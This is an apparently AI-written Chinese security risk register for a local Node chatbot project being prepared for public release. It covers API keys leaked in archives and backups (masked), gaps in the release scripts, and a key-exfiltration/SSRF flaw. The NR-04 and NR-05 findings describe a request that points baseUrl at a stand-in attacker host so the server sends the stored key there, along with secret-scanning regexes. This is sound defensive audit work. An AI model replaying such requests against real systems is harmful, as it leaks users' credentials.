# 新需求独立风险登记册（newreq-risk-register）

- 任务：t17 失败任务补跑——独立风险识别（对应三项新需求 + 前序 R-01~R-16 / B1-B3 逐条复核）
- 审查员：newreq-risk（独立子代理）
- 时间：2026-12-13（Asia/Shanghai）
- 立场：**默认任何既有说法都可能是错的**；先独立取证再判断；凡风险给 path:line 或可复现命令；证据不足标【证据不足/无法确认】。
- 方法：只读；`read` / `grep` / `pwsh` / 内置 node（`C:\Users\马老板\.dsh\dsh-runtimes\dsh-primary-runtime\dependencies\node\bin\node.exe`）做内存复现。**全程未修改被审项目任何文件；未真实访问外网；未触碰任何密钥明文——所有输出只写 `sk-****后4位`。**
- 被审对象：`D:\whale-girl-3.2.1-full`；归档 `D:\Users\马老板\Downloads\liaoyian\whale-girl-3.2.1-full_PRE-outfit_20261211-1155.zip`；待发布仓 `D:\Users\马老板\Downloads\liaoyian\_github-publish`。
- **行号时点说明（L1 复审补充）**：本文档为 2026-12-13 12:24 时点的过程记录，其中 `server.js` 的 hub 相关行号（如 `3740-3784/3799-3846/3786-3797`）为该时刻快照值。后续修复致行号漂移；**当前权威行号以 `最终交付报告-20261213.md` 为准**：`/api/hub/use`=`server.js:3817`、`/api/hub/models`=`3863`、`/api/hub/import`=`3876`。本册行号仅作历史留痕，不代表当前状态。
- **风险状态说明（L2 复审补充）**：下文风险级别与"公开上传前阻断清单（未勾选）"为 12:24 时点判定，**不代表当前修复状态**；是否已修/降级以 `最终交付报告-20261213.md` §1/§3 为准（其中 NR-05 经评估维持 P1、未降级）。

## 风险等级定义
- **P0 阻断**：公开上传即造成真实密钥泄露，或存在可把存档 Key 发送到任意主机的外泄原语；发布前必须处理。
- **P1 必改**：功能承诺与实现矛盾，或关键防护缺失导致用户做出错误安全判断。
- **P2 澄清**：边界/文档口径问题，需说明或补测。
- **P3 留痕**：无法确认事项，保留记录不夸大。

---

## 一、密钥泄露面

### NR-01 / **P0阻断** / 归档 zip 与源目录含真实 API Key；现有 build-release.ps1 排除规则拦不住；公开上传即泄露
- **触发条件**：把 `whale-girl-3.2.1-full_PRE-outfit_20261211-1155.zip`（118 MB）或 `D:\whale-girl-3.2.1-full` 源目录中的密钥文件加入待发布仓并 push 到 GitHub。
- **证据（本次独立实测，均为 masked）**：
  - zip 条目流读取（不解压）：`zip entries=2834`；`zip!config.json: bytes=34788 skCount=3 sample=sk-****c7b8(len 35)`；`zip!server.js: bytes=328912 skCount=1 sample=sk-****3456(len 20)`；`zip *.bak-* entries=19`。
    - 复现：`Add-Type -AssemblyName System.IO.Compression.FileSystem; $z=[IO.Compression.ZipFile]::OpenRead($zp); ... StreamReader($e.Open()).ReadToEnd(); [regex]::Matches($txt,'sk-[A-Za-z0-9._\-]{4,}')`
    - **与前序 B1 的差异**：B1 写 `config.json skCount=1`，本次实测为 **3**（35 字符的 `sk-****c7b8` 与另两条 ASR/TTS 长 key，见源目录对应行）。计数口径不同不影响「zip 含真 key」结论，但说明前序计数不可直接照抄。
  - 源目录：`config.json: skCount=3 sample=sk-****c7b8(len 35)`；`config.json.bak`: skCount=3；`config.json.bak_strictauth_20261126_070405`: skCount=3；`data/settings.json`: skCount=1 `sk-****6d67(len 35)`。明文行：`config.json:16 sk-****c7b8(35)`、`:339 sk-****lZeQ(115)`、`:389 sk-****FpPc(116)`。
  - **排除规则拦不住**：`scripts/build-release.ps1:39-42` 的 `/XF` 只含 `config.json`、`*.log`、`*.png`、`*.jpg`、`*.bak-*`；`config.json.bak` / `config.json.bak_strictauth_*` 命名不匹配 `*.bak-*`（后者是 `.bak_` 不是 `.bak-`）；`.workbuddy\tmp\*.json` 与 `_audit\*\config.json` 快照同样不被任何规则命中。`scripts/deploy.ps1:29-31` 同理。
  - **无内容级闸口**：`build-release.ps1:70-89` 第 5 步只读 5 个 feature needle（`visionApiKey` 等），不查密钥；`scripts/release-check.js:128-134` 的 `--release` 只查 `data/`、`config.json`、`runtime/`、`wechatauto_db/` 是否存在。实测 `scan-secrets.js` 虽存在（3770 B），但 `build-release.ps1`、`deploy.ps1`、`release-check.js`、`package.json` **均无引用**（逐一正则复核 = False）。此点独立复核与 R-01/B2/B3 一致，但不是照抄——结论来自本次重新跑的计数与 grep。
- **缓解建议**：①把该 zip 与所有 `config*.json` / `.workbuddy\tmp\config*` / `_audit\*\config.json` 移出任何待发布目录；②`build-release.ps1` 增内容级闸口：`node scripts/scan-secrets.js --json` 命中真实 Key 即 throw，并在第 5 步对 zip 成品逐条目扫描；③`/XF` 补 `*.bak`、`*.bak_*`；④zip 内 `sk-****c7b8` 与两只 `sk-ws-` 长 key 视同**已泄露**，提示用户去服务商控制台轮换（本代理只提示，不执行轮换）。
- **是否【无法确认】**：否（zip 与源目录含真 key、规则不覆盖均为实测）。

### NR-02 / **P0阻断** / 待发布 GitHub 仓当前未见真 key，但「最终上传范围」未定；一旦把源目录或 zip 纳入即触发 NR-01
- **触发条件**：captain 最终 `git add` 的范围包含上述任一含密钥文件，或直接把整个 `liaoyian` 工作区目录作为仓库。
- **证据**：`_github-publish` 仓当前 `git ls-files` = 11 个文件，均为报告类 md；`git grep -E 'sk-[A-Za-z0-9]{20,}'` 无命中（README 的 3 处 `sk-` 命中实为文件名 `risk-register.md` 的子串 `sk-register.md`，假阳性）。两个源根 `D:\Users\马老板\Downloads\liaoyian` 与 `D:\whale-girl-3.2.1-full` **均无 `.git`**，只有 `_github-publish` 有。`.gitignore:2-5` 只忽略 `data/`、`config.json`、`wechatauto_logs/`、`wechatauto_db/`，**未忽略** `config.json.bak*`、`*.bak_*`、`.workbuddy/`、`_audit/`、`*.zip`（`*.zip` 在 `:20` 被忽略——zip 不会误入库，但源目录文件仍会）。
- **无法确认**：用户/captain 最终到底 add/push 哪些文件、是否已向任何远端 push 过——本次只读无法看到未提供的 git remote / 最终清单，标注【无法确认】。能否确认的是：**当前已跟踪的 11 个文件不含真 key**；风险在「未来添加范围」。
- **缓解建议**：发布前 `git -C _github-publish ls-files` 与 `git status --short` 逐项核对；对全部待 add 文件跑 `sk-` 内容级扫描；不要用 `git add .` 从工作区根批量加入。

### NR-03 / **P0阻断** / Key 是否已被外发、是否已存在于任何远端 git 历史——【无法确认】，但需按「可能已泄露」处理
- **触发条件**：若上述 zip 曾以任何形式上传（网盘、IM、HTTP、git push），rostering key 已脱离本机。
- **证据**：只读手段仅能确认 zip 与源目录**存在**真 key（NR-01），无法访问任何远端仓库历史、无法读取网络日志；前序 B1 称「zip 已泄露」的「已外发」部分同样无远端证据。
- **缓解建议**：用户自行确认是否曾上传该 zip / 任何含 key 产物；在确认前按最坏情况处理（轮换 + 检查远端历史）。本项**只提示，不执行**。
- **是否【无法确认】**：是。

---

## 二、模型导入/切换的安全风险

### NR-04 / **P0阻断** / `/api/settings/test` 的 `llm.probe(overrides)` 存在「把存档 Key POST 到任意主机」的外泄原语；同源防护可被 baseUrl-only 与 provider 切换绕过
- **触发条件**：本机进程或已拿到同源页面的脚本向 `/api/settings/test` POST `{"baseUrl":"http://<攻击者主机>"}`，服务端即把 config 里的真实 API Key 作为 `Authorization: Bearer` 发往该主机。
- **证据（本次内存复现，无外网；node 脚本本地起 HTTP sink）**：
  - 调用链：`server.js:3970-3982` `/api/settings/test`（写接口，仅过全局 `checkWriteGuard`：`server.js:3537-3559` 对回环无 Origin 请求放行，无 token 要求）→ `runtime.llm.probe({overrides:body})` → `src/llm.js:353-423` → `src/config.js:1004-1070 resolveRuntime` → `src/llm.js:218-273 _open`（`:234 headers.Authorization = 'Bearer ' + this.apiKey`；`:222 endpoint()`，`:146-150 endpoint = baseUrl + '/chat/completions'`）。
  - `src/llm.js:388-411` 的同源校验**只在 `patch.provider` 存在且未带新 key 时触发**。baseUrl-only 覆盖时不进入该分支。
  - 复现 A：`probe({overrides:{baseUrl:'http://127.0.0.1:<sink>'}})` → sink 实收 `POST /chat/completions`，`auth=Bearer sk-****c7b8(len 35)`，`probe.ok=true`。**存档 Key 被发到任意指定主机。**
  - 复现 B：`probe({overrides:{provider:'deepseek',baseUrl:'http://127.0.0.1:<sink>'}})` → sink 实收 `auth=sk-****c7b8(len 35)`，`ok=true`。因 `settings.keys` 只有 `custom`，provider=deepseek 时 `:390 saved.keys['deepseek']` 为空 → 整个同源分支不执行 → `resolveRuntime` 从 `deepseek.apiKey`（config.json:16）取到真 key（实测 `apiKeySource=deepseek.apiKey(config)`）。
  - 复现 C（对照组）：`provider:'custom' + evilBase` → 触发 `:403` 同源拒绝，`ok=false`，sink 未收到请求。证明防护**仅对当前 provider 生效**，切换 provider 或只改 baseUrl 即可绕过。
  - 独立的 `resolveRuntime` 复现：`override baseUrl only (evil): provider=custom apiKeySource=deepseek.apiKey(config) apiKey=****c7b8 baseUrl=http://evil.example.invalid mock=false endpoint=.../chat/completions willSendAuth=true`。
- **与既有判断的关系**：`src/llm.js:384-387` 注释明确承认这是「把 Key POST 到 evil.com 的外泄原语」并加了防护，但防护**条件不完整**（baseUrl-only / 跨 provider 未覆盖）。这是对「同源校验已覆盖」说法的直接反证，不是照抄。
- **缓解建议**：把同源校验改为**无条件**针对「最终实际使用的 apiKey 来源」与「最终 baseUrl」比对：只要 `patch.baseUrl` 或 `patch.provider` 任一变化且未显式提供 apiKey，而 resolved key 来自存档（settings.apiKey / settings.keys / llm.apiKey / deepseek.apiKey / providerKeys / env），就必须先校验新 baseUrl 与 key 的原归属同源，否则拒绝复用存档 Key；`/api/settings/test` 补 `checkSettingsWriteAuth`（当前它没有独立鉴权，仅靠回环放行）。
- **是否【无法确认】**：否（本地可复现）。

### NR-05 / **P1必改** / `/api/hub/import`、`/api/hub/use` 可写入任意 `baseUrl` 并触发外网请求（SSRF / 存档 Key 经 `listModels` 外发），同源校验不覆盖这些路径
- **触发条件**：能调用写接口者 POST `/api/hub/use` 或 `/api/hub/import`，带 `baseUrl/customUrl` 指向内网地址或攻击者主机。
- **证据**：
  - `server.js:3740-3784`：`/api/hub/use` 读 `body.baseUrl`/`body.customUrl`（`:3756/:3760`）交给 `providers.buildSwitchPatch`（`:3754`），chat 分支 `saveSettings + reload`，其它分支 `applyConfigPatch`——**无 URL 主机校验**。
  - `server.js:3799-3846`：`/api/hub/import` 从粘贴文本 `parseImport` 得到 `baseUrl`（`:3826` 直接传入 `buildSwitchPatch`），同样无主机校验；`:3800` 有 `checkSettingsWriteAuth`，但那是同源页面/token 二选一，且对外发目标无约束。
  - `src/providers.js:646-675 listModels`：`resolveProviderKey` 取本家 Key（`:651`）→ `base` 来自 capability 配置（`:654-658`）→ `url = base + '/models'`（`:665`）→ `:667 headers.Authorization='Bearer '+key.value` → `:668 httpsGetJson(url, headers)`。当 custom 的 baseUrl 由上述接口设为任意地址时，这会把本家 Key 发往该地址。
  - `/api/hub/models`（`server.js:3786-3797`）为 GET，无 `checkSettingsWriteAuth`，仅受全局跨站/Host 闸；调用 `providers.listModels`。
  - 自定义 baseUrl 的 SSRF：上述 `httpsGetJson`（`src/providers.js`，https 请求）与 `llm._open`（`http/https` 均支持，`src/llm.js:226`）会向任意 host:port 发请求；`src/config.js:808-812 isLocalUrl` 仅用于判定 `needsKey`（`:1052-1053`），**不阻止**内网地址（`127.0.0.1`/`192.168`/`10.`），反而对本地地址 `needsKey=false` 自动免 Key。
- **与需求2的关系**：需求要求「可自定义」，所以不能简单禁掉自定义 URL；但必须做「存档 Key 不出本地/不出白名单主机」的约束，否则自定义能力即为数据外泄通道。
- **缓解建议**：对 hub import/use 的 baseUrl 做 scheme + host 白名单/黑名单（阻断回环与内网段，除非用户显式开启 `allowLocalEndpoint`）；`listModels` 与 `probe` 共用「Key 与 target 同源」策略；对 `/api/hub/models` 增加鉴权或限流。
- **是否【无法确认】**：否（path/line 与数据流可静态确认；实际外发危害程度取决于部署网络可达性，但原语成立）。

---

## 三、朋友圈模型跨厂商

### NR-06 / **P1必改** / composeMoment 只用 `model` 覆盖模型名，不覆盖 provider/key/baseUrl；选别家模型会打错接口并静默回退，用户被误导
- **触发条件**：用户在朋友圈配置里把 `moments.model` 填成别家模型名（如 `glm-4`、`qwen-max`），而当前聊天 provider/key 仍是另一家。
- **证据**：
  - `server.js:1985-1998`：`const wantModel = cfg.model || ''` → `runtime.llm.complete({..., model: wantModel, temperature:0, timeoutMs: cfg.modelTimeoutMs||180000})`；catch 后 `:1996` 仅 warn「回退默认模型」→ `:1997 runtime.llm.complete({...})`；`:1999-2002` 返回 `ok:true`、`:2002 model: wantModel || runtime.llm.model`——**即便回退了仍把「想要的模型名」报给用户**。
  - `src/llm.js:184-186 buildPayload`：`model: /^[a-zA-Z0-9._\-/:]{1,80}$/.test(wantModel) ? wantModel : this.model`——只替换 payload 里的 model 字符串；baseUrl/Authorization 仍来自 `this`（当前聊天 provider，`:218-234`）。→ 拿 A 家 Key 打 A 家域名但用 B 家模型名 → HTTP 400/404（模型不存在）或额度错误。
  - 回退 `:1997` 用聊天默认模型重新调用，成功即 `ok:true`，用户看到朋友圈正常生成但**实际并非所选模型**，且 `:2002` 仍显示所选名——错误被掩盖。
  - **文档与代码矛盾**：`config.json:180` 注释「留空跟随聊天模型」，但 `src/moments.js:163` `model: String(c.model||'').trim() || 'deepseek-reasoner'`——留空强制 deepseek-reasoner；若聊天 provider 非 deepseek，留空同样触发本风险。
  - 无 moments 专属 provider/key：`server.js` 全文无 `moments.provider`/`moments.baseUrl`/`moments.apiKey` 注入 llm 的路径；`/api/hub/import` 的 CAPABILITIES 无 moments 能力（见 gap 分析 §2），模型导入无法覆盖朋友圈。
- **缓解建议**：①给朋友圈模型选择增加 provider/model 绑定（走 `/api/hub/use` 的能力维度，或允许 `moments.provider` + `resolveProviderKey`）；②回退时把 `usedFallback`/`actualModel` 显式返回并在 UI 标红，禁止 `model` 字段谎报；③修正 `src/moments.js:163` 与 `config.json:180` 的「留空」语义矛盾。
- **是否【无法确认】**：否（机制可静态确认；具体 HTTP 错误码取决于服务商，标注为推断处已说明）。

---

## 四、共享 Key 池

### NR-07 / **P1必改** / `resolveRuntime` 不读 `providerKeys`：「能力中心填的 Key 聊天没用到」的落差
- **触发条件**：用户只在能力中心（`/api/hub/keys` → `providers.saveProviderKey`）填 Key，未在传统设置页填 `apiKey`，然后聊天。
- **证据**：
  - `src/config.js:1004-1070 resolveRuntime` 的 apiKey 候选链：`:1013-1018` `settings.apiKey` → `llm.apiKey` → `deepseek.apiKey`(config) → `env.DEEPSEEK_API_KEY`；**全函数无 `providerKeys` 引用**（grep 0 match）。
  - `src/providers.js:339-349 readProviderKeys`、`:386-456 resolveProviderKey` 才是读 `providerKeys` 的函数，但聊天主链 `src/llm.js:414 resolveRuntime(this.config, patch)` 走的是 `resolveRuntime`，不经过 `resolveProviderKey`。
  - 实测当前 `data/settings.json`：`providerKeys` 子节点数 **0**，Key 实际放在旧的 `keys.custom`（`sk-****6d67 len35`），`settings.apiKey=false`，`settings.provider=custom`。`resolveRuntime` 从 `deepseek.apiKey`(config.json:16) 取到 `sk-****c7b8` 而非 `keys.custom` 的 `sk-****6d67`——即**聊天用的 Key 与用户在能力中心看到的 Key 不是同一把**。
  - 这直接印证需求2「一家一把、全功能共用」在聊天链路上不成立：能力中心存的新池与聊天解析的旧字段是两套。
- **缓解建议**：让 `resolveRuntime` 的候选链加入 `resolveProviderKey(config, provider, {legacy:[...]})`，以 `readProviderKeys()[provider]` 作为该 provider 的显式来源；或统一所有能力（含聊天）走 `resolveProviderKey`；迁移/合并旧 `keys` 与 `config.apiKey`。
- **是否【无法确认】**：否（实测候选链与当前 settings 结构均为直接证据）。

### NR-08 / **P2澄清** / custom「本地/内网免 Key」承诺与实现矛盾
- **触发条件**：用户给 custom 填本地/内网接口地址且不填 Key。
- **证据**：`src/providers.js:118 hint`「本地或内网地址会自动免 Key」；但 `KEY_PROVIDERS.custom`（`:113-119`）**无 `needsKey:false`**；`:551/:565 capabilityStatus` 以 `needsKey !== false` 判为需 Key；`resolveProviderKey`（`:386-456`）只对 ollama（`:109 needsKey:false`）免 Key，无 custom 内网特判。`resolveRuntime`（`src/config.js:1052-1053`）确有 `isLocalUrl` → `needsKey=false`，但那是聊天 `llm` 客户端内部判定，**不改变能力中心 UI 显示**，也不写入 providerKeys 解析。→ UI 显示「还没 Key」，与 hint 矛盾。
- **是否【无法确认】**：全项目范围是否另有绕过路径（imagegen/tts 等）——本次只逐行核了 providers.js/config.js/llm.js，**全项目穷尽未做**，标注【无法确认】；但在已核文件中矛盾成立。
- **缓解建议**：要么给 custom 补 `needsKey:false` 或在 `resolveProviderKey` 加内网特判，要么改 hint 措辞，别承诺未实现的「自动免 Key」。

---

## 五、未验证信息（明确标注）

| 项 | 状态 | 说明 |
|---|---|---|
| 端到端连通（Key 真能调通、模型真能生成） | 【无法确认】 | 本审查全程静态 + 本地 sink，未启动服务、未真实调用任何模型接口（NR-04 的 sink 是本地假服务）。账号欠费等外部状态无法确认。 |
| 密钥是否已实际外发到任何主机/远端 | 【无法确认】 | 见 NR-03；只读手段看不到远端历史与网络日志。 |
| GitHub 最终上传范围 | 【无法确认】 | 见 NR-02；当前 `_github-publish` 11 个已跟踪文件无真 key，但最终 `git add` 清单未提供。 |
| custom 内网免 Key 是否真实现 | 【无法确认】 | 见 NR-08；`providers.js` 内不成立，全项目未穷尽。 |
| zip 精确生成方式 / 是否曾随其他产物外发 | 【无法确认】 | 该 zip 含 19 个 `*.bak-*` 却被 `build-release.ps1:41 /XF *.bak-*` 排除，证明它不是该脚本产物；生成命令与操作者无法确认，但含真 key 是实测。 |

---

## 六、前序风险独立复核结论（不照抄）
- **R-01（zip 含真 key）**：成立，且本次计数为 3（前序记 1）——见 NR-01。
- **R-02（pan123-capture.json 抓包字段）**：本次未逐文件复核该文件内容（超出五项主题）；保留前序结论，标注为**未独立复核**，不并入本册新风险。
- **R-03 / B2（多处明文 + bak/workbuddy 快照漏网）**：成立——config.json.bak / .bak_strictauth / data/settings.json 均实测含真 key；`.workbuddy\tmp\` 快照本次未逐个读取，不照抄前序具体文件名，仅确认「现有规则不覆盖这类命名」。
- **B3（无内容级闸口）**：成立——build-release.ps1 / deploy.ps1 / release-check.js / package.json 均无 scan-secrets 引用；zip 复核只查 5 个 feature needle。
- **B1（zip 已泄露）**：「含真 key」成立；「已外发」部分【无法确认】——见 NR-03。

---

## 七、公开上传前的阻断清单（P0，必须全部完成）
1. [ ] 把 `whale-girl-3.2.1-full_PRE-outfit_20261211-1155.zip` 与所有 `config*.json`、`*.bak*`、`data/`、`.workbuddy\tmp\config*`、`_audit\*\config.json` 移出任何待发布/待 push 目录。
2. [ ] 轮换 zip 与源目录暴露的真实 Key：`sk-****c7b8(35)`、`sk-****lZeQ(115)`、`sk-****FpPc(116)`、`sk-****6d67(35)`，以及 zip 内 `sk-****3456(20)`（测试假值亦建议清理）；轮换前不要认为「只是归档」可豁免。
3. [ ] 给 `build-release.ps1` / `release-check.js` 加内容级密钥闸口（`scan-secrets.js --json` 命中即失败；zip 成品逐条目扫描），`/XF` 补 `*.bak`、`*.bak_*`。
4. [ ] 修复 NR-04 的 `llm.probe` 同源校验：改为对「最终 key 来源 vs 最终 baseUrl」无条件同源判定，并给 `/api/settings/test` 补 `checkSettingsWriteAuth`。
5. [ ] 对 `/api/hub/import`、`/api/hub/use`、`/api/hub/models` 的自定义 baseUrl 做主机白名单/内网阻断，堵住存档 Key 经 `listModels`/`probe` 外发与 SSRF。
6. [ ] 发布前对 `_github-publish` 执行 `git ls-files`、`git status --short`、`git grep -E 'sk-[A-Za-z0-9]{20,}'` 三连检查，确认待 push 文件零真 key（当前已跟踪 11 文件通过，但需在最终 add 后重跑）。

（P1 必改但非上传阻断：NR-06 朋友圈跨厂商静默回退、NR-07 共享 Key 池未接入聊天、NR-08 custom 免 Key 口径；建议随本次需求一并修。）

---

*本册为独立风险识别：以指出问题为第一优先；凡未亲自验证者一律标注无法确认；全文密钥只以 `sk-****后4位(长度)` 形式出现，无任何明文。*
